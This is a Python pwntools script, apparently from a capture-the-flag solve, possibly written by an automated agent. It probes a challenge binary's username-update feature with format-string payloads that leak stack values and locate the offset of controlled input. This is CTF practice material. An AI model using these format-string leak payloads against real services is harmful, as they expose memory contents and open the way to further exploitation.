#!/usr/bin/env python3
from pwn import *
import re

context.log_level = "error"
BIN = "/work/solve/attempt-codex-01/extracted/chal/share/chal"
LD = "/work/solve/attempt-codex-01/libc/ld-linux-x86-64.so.2"
LIBDIR = "/work/solve/attempt-codex-01/libc"
HOST = "txg.chal2.teagod.tech"
PORT = 16767

def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process([LD, "--library-path", LIBDIR, BIN])

def menu(io, n):
    io.recvuntil(b"> ")
    io.sendline(str(n).encode())

def reg(io, data):
    menu(io, 1)
    io.recvuntil(b"username: ")
    io.send(data)
    return io.recvuntil(b"> ", timeout=1)

def show(io, slot=0):
    io.sendline(b"2")
    io.recvuntil(b"slot: ")
    io.sendline(str(slot).encode())
    return io.recvuntil(b"> ", timeout=1)

def upd(io, slot, data):
    io.sendline(b"4")
    io.recvuntil(b"slot: ")
    io.sendline(str(slot).encode())
    io.recvuntil(b"new username: ")
    io.send(data)
    return io.recvuntil(b"> ", timeout=1)

def main():
    # Register one slot then use update for long format strings.
    io = start()
    reg(io, b"AAAA\n")
    payload = b"|".join([f"%{i}$p".encode() for i in range(1, 45)]) + b"\n"
    upd(io, 0, payload)
    out = show(io, 0)
    print("[leak-output]")
    print(out.decode("latin1", errors="replace"))
    io.close()

    # Find where controlled bytes appear as positional args.
    io = start()
    reg(io, b"BBBB\n")
    marker = b"AAAABBBBCCCCDDDD"
    payload = b""
    for i in range(1, 35):
        payload += f"%{i}$016lx.".encode()
    payload += marker + b"\n"
    upd(io, 0, payload)
    out = show(io, 0)
    print("[marker-output]")
    print(out.decode("latin1", errors="replace"))
    io.close()

if __name__ == "__main__":
    main()
